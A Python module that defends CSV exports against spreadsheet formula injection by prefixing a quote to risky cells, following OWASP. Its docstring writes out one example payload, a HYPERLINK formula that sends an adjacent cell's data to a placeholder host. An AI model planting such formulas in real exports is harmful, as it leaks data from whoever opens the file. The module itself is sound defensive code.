"""CSV cells a spreadsheet reads as text, never as a formula (OWASP "CSV Injection").

Excel, LibreOffice and Google Sheets evaluate a cell whose text starts with =, +, -, @,
TAB or CR: an investee named '=HYPERLINK("http://x/?d="&A1,"open")' becomes a link that
sends the next cell away when clicked. Export text comes from any write-capable credential
(names, units, stage keys that become field paths) and from the request itself, and the
owner and the assuror open the file, so each such cell gets the OWASP remedy: a single
quote in front, which the spreadsheet shows as text and never evaluates.

Numbers keep their sign. An int or float is never text, and a string that is a plain
decimal number ("-3", "+1e-05") is a number to the spreadsheet, not a formula.
"""
import re
from typing import Any

TRIGGERS = ("=", "+", "-", "@", "\t", "\r")
_PLAIN_NUMBER = re.compile(r"[+-]?(\d+\.?\d*|\.\d+)([eE][+-]?\d+)?")


def cell(value: Any) -> Any:
    """`value` as a CSV cell no spreadsheet evaluates."""
    if value is None or isinstance(value, (int, float)):        # bool is an int
        return value
    text = str(value)
    if text.startswith(TRIGGERS) and not _PLAIN_NUMBER.fullmatch(text):
        return "'" + text
    return text
